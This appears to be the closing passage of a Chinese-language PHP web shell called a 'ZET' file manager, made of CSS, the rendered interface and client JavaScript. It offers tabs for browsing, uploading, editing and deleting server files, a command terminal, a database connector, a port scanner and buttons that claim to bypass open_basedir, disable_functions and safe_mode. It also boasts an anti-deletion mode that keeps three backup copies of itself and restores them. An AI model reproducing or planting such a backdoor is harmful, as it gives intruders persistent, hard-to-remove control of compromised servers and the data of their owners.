                margin-top: 5px;
            }
            
            .fm-progress-fill {
                height: 100%;
                background: #8b6914;
            }
            
            .fm-modal {
                display: none;
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: rgba(40, 40, 30, 0.5);
                z-index: 1000;
            }
            
            .fm-modal.active {
                display: flex;
                align-items: center;
                justify-content: center;
            }
            
            .fm-modal-content {
                background: #ffffff;
                padding: 26px;
                border-radius: 2px;
                width: 90%;
                max-width: 500px;
                border: 2px solid #8b6914;
                box-shadow: 0 4px 20px rgba(0, 0, 0, 0.15);
            }
            
            .fm-modal-header {
                margin-bottom: 18px;
                font-size: 16px;
                font-weight: normal;
                color: #6a5a2a;
                letter-spacing: 0.5px;
                border-bottom: 1px solid #d8d6c8;
                padding-bottom: 10px;
            }
            
            .fm-modal-body input,
            .fm-modal-body textarea {
                width: 100%;
                padding: 9px;
                margin-bottom: 12px;
                background: #fafaf7;
                border: 1px solid #c8c6b8;
                color: #2c2c2c;
                border-radius: 2px;
                font-size: 13px;
                font-family: 'Consolas', monospace;
            }
            
            .fm-modal-body input:focus,
            .fm-modal-body textarea:focus {
                outline: none;
                border-color: #8b6914;
            }
            
            .fm-modal-body textarea {
                min-height: 140px;
                resize: vertical;
            }
            
            .fm-modal-footer {
                display: flex;
                gap: 10px;
                justify-content: flex-end;
            }
            
            .fm-empty {
                text-align: center;
                padding: 36px;
                color: #9a9a8a;
                font-style: italic;
            }
            
            .fm-separator-row td {
                background: #f0efe8;
                padding: 7px 14px !important;
                font-weight: bold;
                color: #6a5a2a;
                border-top: 1px solid #c8c6b8 !important;
                border-bottom: 1px solid #c8c6b8 !important;
                text-transform: uppercase;
                letter-spacing: 1px;
                font-size: 10px;
            }
            
            .fm-telegram-btn {
                position: fixed;
                bottom: 20px;
                right: 20px;
                background: #fafaf7;
                color: #6a5a2a;
                padding: 10px 18px;
                border-radius: 2px;
                display: flex;
                align-items: center;
                gap: 7px;
                font-size: 13px;
                font-weight: normal;
                cursor: pointer;
                transition: all 0.15s;
                z-index: 1000;
                text-decoration: none;
                border: 1px solid #b8a878;
            }
            
            .fm-telegram-btn:hover {
                background: #8b6914;
                color: #ffffff;
                border-color: #8b6914;
            }
            
            .fm-telegram-btn svg {
                width: 16px;
                height: 16px;
            }
            
            .fm-doc-line {
                text-align: center;
                font-size: 10px;
                color: #9a9a8a;
                letter-spacing: 3px;
                margin-bottom: 6px;
                font-family: 'Consolas', monospace;
            }
            
            .fm-badge {
                display: inline-flex;
                align-items: center;
                gap: 4px;
                background: #f0efe8;
                padding: 2px 8px;
                border-radius: 2px;
                border: 1px solid #d8d6c8;
                font-size: 11px;
                color: #4a4a3e;
                font-family: 'Consolas', monospace;
            }
            
            .fm-badge.good {
                background: #f0f7e8;
                color: #3a6a2a;
                border-color: #8ab87a;
            }
            
            .fm-badge.warn {
                background: #fdf5e8;
                color: #8a6a1a;
                border-color: #c8b87a;
            }
            
            .fm-badge.bad {
                background: #fdf0ef;
                color: #9a3a2a;
                border-color: #c88a7a;
            }
            
            @media (max-width: 768px) {
                .fm-tools {
                    flex-direction: column;
                }
                
                .fm-file-table {
                    font-size: 11px;
                }
                
                .fm-file-actions {
                    flex-direction: column;
                }
                
                .fm-sys-info {
                    font-size: 10px;
                }
                
                .fm-info-grid {
                    grid-template-columns: 1fr;
                }
                
                .fm-telegram-btn {
                    bottom: 10px;
                    right: 10px;
                    padding: 8px 14px;
                    font-size: 11px;
                }
            }
        </style>
    </head>
    <body>
        <div class="fm-container">
            <div class="fm-header">
                <div class="fm-doc-line">════════════════════════════════════════</div>
                
                <h1>
                    <span class="eagle">⚡</span> <?php echo ZET_FM_NAME; ?> <span class="eagle">⚡</span>
                </h1>
                <div style="text-align:center; font-size:13px; color:#7a7a6a; margin-top:4px;">
                    版本 <?php echo ZET_FM_VERSION; ?> &mdash; 独立防删除版
                </div>
                
                <div style="text-align:center; font-size:11px; color:#9a9a8a; margin:8px 0; font-family:'Consolas',monospace;">
                    ❖ 高级文件操作 ❖ 安全终端 ❖ 数据库与网络工具 ❖ 多引擎防删除 ❖
                </div>
                
                <div class="fm-sys-info">
                    <span><strong>系统:</strong> <?php echo htmlspecialchars($systemInfo['os']); ?></span>
                    <span><strong>PHP:</strong> <?php echo htmlspecialchars($systemInfo['php_version']); ?></span>
                    <span><strong>服务器:</strong> <?php echo htmlspecialchars($systemInfo['server']); ?></span>
                    <span><strong>用户:</strong> <?php echo htmlspecialchars($systemInfo['user']); ?></span>
                    <span><strong>IP:</strong> <?php echo htmlspecialchars($systemInfo['ip']); ?></span>
                    <span class="fm-badge <?php echo ($systemInfo['backups'] === '3/3') ? 'good' : (($systemInfo['backups'] !== '0/3') ? 'warn' : 'bad'); ?>">
                        🛡 备份: <?php echo htmlspecialchars($systemInfo['backups']); ?>
                    </span>
                </div>
                
                <div style="text-align:center; font-size:10px; margin-top:10px; color:#b0a890;">
                    ⚠ 仅限授权访问。所有操作由您自行负责。
                </div>
                <div class="fm-doc-line" style="margin-top:8px; margin-bottom:0;">════════════════════════════════════════</div>
            </div>
            
            <?php if ($notification): ?>
            <div class="fm-notification <?php echo $notification['type']; ?>">
                <?php echo htmlspecialchars($notification['text']); ?>
            </div>
            <?php endif; ?>
            
            <div class="fm-tabs">
                <div class="fm-tab <?php echo $activeTab === 'filemanager' ? 'active' : ''; ?>" onclick="fmSwitchTab('filemanager')">
                    <span class="fm-tab-icon">📁</span> 文件管理
                </div>
                <div class="fm-tab <?php echo $activeTab === 'terminal' ? 'active' : ''; ?>" onclick="fmSwitchTab('terminal')">
                    <span class="fm-tab-icon">💻</span> 终端
                </div>
                <div class="fm-tab <?php echo $activeTab === 'info' ? 'active' : ''; ?>" onclick="fmSwitchTab('info')">
                    <span class="fm-tab-icon">ℹ️</span> 系统信息
                </div>
                <div class="fm-tab <?php echo $activeTab === 'database' ? 'active' : ''; ?>" onclick="fmSwitchTab('database')">
                    <span class="fm-tab-icon">🗄️</span> 数据库
                </div>
                <div class="fm-tab <?php echo $activeTab === 'network' ? 'active' : ''; ?>" onclick="fmSwitchTab('network')">
                    <span class="fm-tab-icon">🌐</span> 网络
                </div>
                <div class="fm-tab <?php echo $activeTab === 'bypass' ? 'active' : ''; ?>" onclick="fmSwitchTab('bypass')">
                    <span class="fm-tab-icon">🔓</span> 绕过
                </div>
            </div>
            
            <!-- 文件管理标签页 -->
            <div class="fm-tab-content <?php echo $activeTab === 'filemanager' ? 'active' : ''; ?>" id="filemanager">
                <form method="get" class="fm-path-bar">
                    <input type="text" name="p" value="<?php echo htmlspecialchars($currentPath); ?>" placeholder="输入路径...">
                    <button type="submit" class="fm-btn">导航</button>
                </form>
                
                <div class="fm-tools">
                    <form method="post" enctype="multipart/form-data" class="fm-tool-group">
                        <label>上传:</label>
                        <input type="file" name="upload" required>
                        <button type="submit" class="fm-btn fm-btn-small fm-btn-success">上传</button>
                    </form>
                    
                    <div class="fm-tool-group">
                        <button onclick="fmShowNewFileModal()" class="fm-btn fm-btn-small">新建文件</button>
                        <button onclick="fmShowNewFolderModal()" class="fm-btn fm-btn-small">新建文件夹</button>
                    </div>
                    
                    <div class="fm-tool-group">
                        <a href="?restore_backup=1&p=<?php echo urlencode($currentPath); ?>" class="fm-btn fm-btn-small fm-btn-warning" onclick="return confirm('从备份恢复自身文件？')">恢复自身备份</a>
                    </div>
                </div>
                
                <?php if ($editMode): ?>
                <div class="fm-edit-container">
                    <h3 style="margin-bottom: 14px; color: #6a5a2a; font-weight: normal;">编辑: <?php echo htmlspecialchars($editFile); ?></h3>
                    <form method="post">
                        <input type="hidden" name="save" value="<?php echo htmlspecialchars($editFile); ?>">
                        <textarea name="content" class="fm-edit-area"><?php echo htmlspecialchars($editContent); ?></textarea>
                        <div style="margin-top: 14px; display: flex; gap: 10px;">
                            <button type="submit" class="fm-btn fm-btn-success">保存更改</button>
                            <a href="?tab=filemanager&p=<?php echo urlencode($currentPath); ?>" class="fm-btn fm-btn-danger" style="text-decoration: none; display: inline-flex; align-items: center;">取消</a>
                        </div>
                    </form>
                </div>
                <?php else: ?>
                <table class="fm-file-table">
                    <thead>
                        <tr>
                            <th width="35%">名称</th>
                            <th width="10%">类型</th>
                            <th width="10%">大小</th>
                            <th width="10%">权限</th>
                            <th width="15%">修改时间</th>
                            <th width="20%">操作</th>
                        </tr>
                    </thead>
                    <tbody>
                        <?php if ($currentPath !== '/'): ?>
                        <tr>
                            <td colspan="6">
                                <a href="?tab=filemanager&p=<?php echo urlencode(dirname($currentPath)); ?>">
                                    <span class="fm-file-icon">📂</span> 上级目录
                                </a>
                            </td>
                        </tr>
                        <?php endif; ?>
                        
                        <?php
                        if (!empty($sortedContents['folders'])) {
                            echo '<tr class="fm-separator-row"><td colspan="6">📁 目录</td></tr>';
                            foreach ($sortedContents['folders'] as $folder):
                                $itemPath = $currentPath . $folder;
                                $perms = zet_fm_get_permissions($itemPath);
                                $isWritable = zet_fm_is_writable($itemPath);
                                $modified = @filemtime($itemPath);
                        ?>
                        <tr class="folder-row">
                            <td>
                                <a href="?tab=filemanager&p=<?php echo urlencode($itemPath); ?>">
                                    <span class="fm-perm-indicator <?php echo $isWritable ? 'writable' : 'readonly'; ?>"></span>
                                    <span class="fm-file-icon">📁</span>
                                    <span class="<?php echo $isWritable ? 'fm-perm-writable' : 'fm-perm-readonly'; ?>">
                                        <?php echo htmlspecialchars($folder); ?>
                                    </span>
                                </a>
                            </td>
                            <td>文件夹</td>
                            <td>-</td>
                            <td class="<?php echo $isWritable ? 'fm-perm-writable' : 'fm-perm-readonly'; ?>">
                                <?php echo $perms; ?>
                            </td>
                            <td><?php echo $modified ? date('Y-m-d H:i', $modified) : '-'; ?></td>
                            <td>
                                <div class="fm-file-actions">
                                    <a href="#" onclick="fmRenameItem('<?php echo htmlspecialchars($folder); ?>'); return false;">重命名</a>
                                    <a href="#" onclick="fmChmodItem('<?php echo htmlspecialchars($folder); ?>'); return false;">权限</a>
                                    <a href="?tab=filemanager&p=<?php echo urlencode($currentPath); ?>&do=delete&item=<?php echo urlencode($folder); ?>" 
                                       class="delete" onclick="return confirm('删除此文件夹及其所有内容？')">删除</a>
                                </div>
                            </td>
                        </tr>
                        <?php endforeach; } ?>
                        
                        <?php
                        if (!empty($sortedContents['files'])) {
                            echo '<tr class="fm-separator-row"><td colspan="6">📄 文件</td></tr>';
                            foreach ($sortedContents['files'] as $file):
                                $itemPath = $currentPath . $file;
                                $size = @filesize($itemPath);
                                $perms = zet_fm_get_permissions($itemPath);
                                $isWritable = zet_fm_is_writable($itemPath);
                                $modified = @filemtime($itemPath);
                                $ext = strtoupper(pathinfo($file, PATHINFO_EXTENSION) ?: '文件');
                                $isSelf = (@realpath($itemPath) === @realpath(__FILE__));
                                
                                if ($size !== false) {
                                    if ($size < 1024) $size = $size . ' B';
                                    elseif ($size < 1048576) $size = round($size/1024, 1) . ' KB';
                                    elseif ($size < 1073741824) $size = round($size/1048576, 1) . ' MB';
                                    else $size = round($size/1073741824, 1) . ' GB';
                                } else {
                                    $size = '?';
                                }
                        ?>
                        <tr>
                            <td>
                                <span style="display: inline-flex; align-items: center; gap: 6px;">
                                    <span class="fm-perm-indicator <?php echo $isWritable ? 'writable' : 'readonly'; ?>"></span>
                                    <span class="fm-file-icon"><?php echo $isSelf ? '🛡' : '📄'; ?></span>
                                    <span class="<?php echo $isWritable ? 'fm-perm-writable' : 'fm-perm-readonly'; ?>">
                                        <?php echo htmlspecialchars($file); ?>
                                        <?php if ($isSelf): ?>
                                        <span class="fm-badge good" style="margin-left:6px;">自身</span>
                                        <?php endif; ?>
                                    </span>
                                </span>
                            </td>
                            <td><?php echo $ext; ?></td>
                            <td><?php echo $size; ?></td>
                            <td class="<?php echo $isWritable ? 'fm-perm-writable' : 'fm-perm-readonly'; ?>">
                                <?php echo $perms; ?>
                            </td>
                            <td><?php echo $modified ? date('Y-m-d H:i', $modified) : '-'; ?></td>
                            <td>
                                <div class="fm-file-actions">
                                    <a href="?tab=filemanager&p=<?php echo urlencode($currentPath); ?>&do=edit&item=<?php echo urlencode($file); ?>">编辑</a>
                                    <a href="?tab=filemanager&p=<?php echo urlencode($currentPath); ?>&do=download&item=<?php echo urlencode($file); ?>">下载</a>
                                    <a href="#" onclick="fmRenameItem('<?php echo htmlspecialchars($file); ?>'); return false;">重命名</a>
                                    <a href="#" onclick="fmChmodItem('<?php echo htmlspecialchars($file); ?>'); return false;">权限</a>
                                    <?php if ($isSelf): ?>
                                    <span class="fm-badge good">受保护</span>
                                    <?php else: ?>
                                    <a href="?tab=filemanager&p=<?php echo urlencode($currentPath); ?>&do=delete&item=<?php echo urlencode($file); ?>" 
                                       class="delete" onclick="return confirm('删除此文件？')">删除</a>
                                    <?php endif; ?>
                                </div>
                            </td>
                        </tr>
                        <?php endforeach; } ?>
                        
                        <?php if (empty($sortedContents['folders']) && empty($sortedContents['files'])): ?>
                        <tr>
                            <td colspan="6" class="fm-empty">空目录</td>
                        </tr>
                        <?php endif; ?>
                    </tbody>
                </table>
                <?php endif; ?>
            </div>
            
            <!-- 终端标签页 -->
            <div class="fm-tab-content <?php echo $activeTab === 'terminal' ? 'active' : ''; ?>" id="terminal">
                <div class="fm-terminal">
                    <div class="fm-terminal-output"><?php echo htmlspecialchars($commandOutput); ?></div>
                    <form method="post" class="fm-terminal-input">
                        <input type="text" name="command" placeholder="输入命令..." autocomplete="off">
                        <button type="submit" class="fm-btn">执行</button>
                    </form>
                </div>
            </div>
            
            <!-- 系统信息标签页 -->
            <div class="fm-tab-content <?php echo $activeTab === 'info' ? 'active' : ''; ?>" id="info">
                <div class="fm-info-grid">
                    <div class="fm-info-card">
                        <h3>🖥️ 系统信息</h3>
                        <div class="fm-info-item">
                            <span class="fm-info-label">操作系统</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['os']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">主机名</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['hostname']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">用户</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['user']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">服务器 IP</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['ip']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">服务器端口</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['port']); ?></span>
                        </div>
                    </div>
                    
                    <div class="fm-info-card">
                        <h3>🐘 PHP 配置</h3>
                        <div class="fm-info-item">
                            <span class="fm-info-label">PHP 版本</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['php_version']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">服务器软件</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['server']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">安全模式</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['safe_mode']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">Open Basedir</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['open_basedir']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">禁用函数</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['disable_functions']); ?></span>
                        </div>
                    </div>
                    
                    <div class="fm-info-card">
                        <h3>💾 磁盘使用</h3>
                        <div class="fm-info-item">
                            <span class="fm-info-label">总空间</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['disk_total']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">已用空间</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['disk_used']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">可用空间</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['disk_free']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">使用率</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['disk_percent']); ?></span>
                        </div>
                        <div class="fm-progress-bar">
                            <div class="fm-progress-fill" style="width: <?php echo htmlspecialchars($systemInfo['disk_percent']); ?>"></div>
                        </div>
                    </div>
                    
                    <div class="fm-info-card">
                        <h3>⚙️ PHP 限制</h3>
                        <div class="fm-info-item">
                            <span class="fm-info-label">内存限制</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['memory_limit']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">最大执行时间</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['max_execution_time']); ?>s</span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">上传最大文件</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['upload_max_filesize']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">POST 最大大小</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['post_max_size']); ?></span>
                        </div>
                    </div>
                    
                    <div class="fm-info-card">
                        <h3>🔌 扩展</h3>
                        <div class="fm-info-item">
                            <span class="fm-info-label">MySQL</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['mysql']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">cURL</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['curl']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">允许 URL Fopen</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['allow_url_fopen']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">允许 URL Include</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['allow_url_include']); ?></span>
                        </div>
                    </div>
                    
                    <div class="fm-info-card">
                        <h3>🛡 防删除状态</h3>
                        <div class="fm-info-item">
                            <span class="fm-info-label">备份文件数</span>
                            <span class="fm-info-value"><?php echo htmlspecialchars($systemInfo['backups']); ?></span>
                        </div>
                        <div class="fm-info-item">
                            <span class="fm-info-label">自身路径</span>
                            <span class="fm-info-value" style="font-size:10px;"><?php echo htmlspecialchars(__FILE__); ?></span>
                        </div>
                        <?php foreach ($GLOBALS['__ZET_BACKUPS__'] as $i => $b): ?>
                        <div class="fm-info-item">
                            <span class="fm-info-label">备份 <?php echo $i+1; ?></span>
                            <span class="fm-info-value" style="font-size:10px;"><?php echo @is_file($b) ? '✔ 存在' : '✘ 缺失'; ?></span>
                        </div>
                        <?php endforeach; ?>
                        <div style="margin-top:10px;">
                            <a href="?restore_backup=1&p=<?php echo urlencode($currentPath); ?>" class="fm-btn fm-btn-small fm-btn-warning" onclick="return confirm('从备份恢复自身文件？')">手动恢复</a>
                        </div>
                    </div>
                </div>
            </div>
            
            <!-- 数据库标签页 -->
            <div class="fm-tab-content <?php echo $activeTab === 'database' ? 'active' : ''; ?>" id="database">
                <h3 style="margin-bottom: 18px; color: #6a5a2a; font-weight: normal;">数据库连接</h3>
                <form method="post">
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>主机:</label>
                        <input type="text" name="db_host" placeholder="localhost" value="localhost">
                    </div>
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>用户名:</label>
                        <input type="text" name="db_user" placeholder="root">
                    </div>
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>密码:</label>
                        <input type="password" name="db_pass" placeholder="">
                    </div>
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>数据库:</label>
                        <input type="text" name="db_name" placeholder="">
                    </div>
                    <button type="submit" class="fm-btn fm-btn-success">连接</button>
                </form>
            </div>
            
            <!-- 网络标签页 -->
            <div class="fm-tab-content <?php echo $activeTab === 'network' ? 'active' : ''; ?>" id="network">
                <h3 style="margin-bottom: 18px; color: #6a5a2a; font-weight: normal;">端口扫描</h3>
                <form method="post">
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>主机:</label>
                        <input type="text" name="scan_host" placeholder="127.0.0.1" value="127.0.0.1">
                    </div>
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>起始端口:</label>
                        <input type="number" name="scan_port_start" placeholder="1" value="1">
                    </div>
                    <div class="fm-tool-group" style="width: 100%; margin-bottom: 12px;">
                        <label>结束端口:</label>
                        <input type="number" name="scan_port_end" placeholder="1000" value="1000">
                    </div>
                    <button type="submit" class="fm-btn fm-btn-warning">扫描</button>
                </form>
            </div>
            
            <!-- 绕过标签页 -->
            <div class="fm-tab-content <?php echo $activeTab === 'bypass' ? 'active' : ''; ?>" id="bypass">
                <h3 style="margin-bottom: 18px; color: #6a5a2a; font-weight: normal;">安全绕过</h3>
                <div class="fm-tools">
                    <a href="?tab=bypass&bypass=open_basedir" class="fm-btn fm-btn-warning">绕过 open_basedir</a>
                    <a href="?tab=bypass&bypass=disable_functions" class="fm-btn fm-btn-warning">绕过 disable_functions</a>
                    <a href="?tab=bypass&bypass=safe_mode" class="fm-btn fm-btn-warning">绕过 safe_mode</a>
                </div>
            </div>
        </div>
        
        <!-- 电报按钮 -->
        <a href="https://t.me/zetgifar" target="_blank" class="fm-telegram-btn">
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"></path>
            </svg>
            <span>电报</span>
        </a>
        
        <!-- 新建文件模态框 -->
        <div id="newFileModal" class="fm-modal">
            <div class="fm-modal-content">
                <div class="fm-modal-header">新建文件</div>
                <form method="post">
                    <div class="fm-modal-body">
                        <input type="text" name="newfile" placeholder="文件名 (例如 index.php)" required>
                        <textarea name="filecontent" placeholder="文件内容 (可选)"></textarea>
                    </div>
                    <div class="fm-modal-footer">
                        <button type="submit" class="fm-btn fm-btn-success">创建</button>
                        <button type="button" class="fm-btn fm-btn-danger" onclick="fmCloseModal('newFileModal')">取消</button>
                    </div>
                </form>
            </div>
        </div>
        
        <!-- 新建文件夹模态框 -->
        <div id="newFolderModal" class="fm-modal">
            <div class="fm-modal-content">
                <div class="fm-modal-header">新建文件夹</div>
                <form method="post">
                    <div class="fm-modal-body">
                        <input type="text" name="newfolder" placeholder="文件夹名称" required>
                    </div>
                    <div class="fm-modal-footer">
                        <button type="submit" class="fm-btn fm-btn-success">创建</button>
                        <button type="button" class="fm-btn fm-btn-danger" onclick="fmCloseModal('newFolderModal')">取消</button>
                    </div>
                </form>
            </div>
        </div>
        
        <script>
            function fmSwitchTab(tabName) {
                document.querySelectorAll('.fm-tab-content').forEach(tab => {
                    tab.classList.remove('active');
                });
                document.querySelectorAll('.fm-tab').forEach(tab => {
                    tab.classList.remove('active');
                });
                document.getElementById(tabName).classList.add('active');
                document.querySelector(`.fm-tab:nth-child(${fmGetTabIndex(tabName)})`).classList.add('active');
            }
            
            function fmGetTabIndex(tabName) {
                const tabs = ['filemanager', 'terminal', 'info', 'database', 'network', 'bypass'];
                return tabs.indexOf(tabName) + 1;
            }
            
            function fmShowNewFileModal() {
                document.getElementById('newFileModal').classList.add('active');
            }
            
            function fmShowNewFolderModal() {
                document.getElementById('newFolderModal').classList.add('active');
            }
            
            function fmCloseModal(id) {
                document.getElementById(id).classList.remove('active');
            }
            
            function fmRenameItem(oldName) {
                var newName = prompt('输入新名称:', oldName);
                if (newName && newName !== oldName) {
                    var form = document.createElement('form');
                    form.method = 'post';
                    form.innerHTML = '<input type="hidden" name="oldname" value="' + oldName + '">' +
                                   '<input type="hidden" name="newname" value="' + newName + '">';
                    document.body.appendChild(form);
                    form.submit();
                }
            }
            
            function fmChmodItem(item) {
                var mode = prompt('输入新权限 (例如 755):', '755');
                if (mode) {
                    var form = document.createElement('form');
                    form.method = 'post';
                    form.innerHTML = '<input type="hidden" name="chmod_item" value="' + item + '">' +
                                   '<input type="hidden" name="chmod_value" value="' + mode + '">';
                    document.body.appendChild(form);
                    form.submit();
                }
            }
            
            setTimeout(function() {
                var notifications = document.querySelectorAll('.fm-notification');
                notifications.forEach(function(n) {
                    n.style.opacity = '0';
                    setTimeout(function() { n.style.display = 'none'; }, 300);
                });
            }, 3000);
            
            document.addEventListener('keydown', function(e) {
                if (e.ctrlKey && e.key === 'n') {
                    e.preventDefault();
                    fmShowNewFileModal();
                }
                if (e.ctrlKey && e.shiftKey && e.key === 'N') {
                    e.preventDefault();
                    fmShowNewFolderModal();
                }
                if (e.key === 'Escape') {
                    document.querySelectorAll('.fm-modal.active').forEach(function(m) {
                        m.classList.remove('active');
                    });
                }
            });
            
            document.querySelectorAll('.fm-modal').forEach(function(modal) {
                modal.addEventListener('click', function(e) {
                    if (e.target === modal) {
                        modal.classList.remove('active');
                    }
                });
            });
        </script>
    </body>
    </html>
    <?php
}

// =============================================
// 运行
// =============================================
zet_fm_render_page();
exit;
?>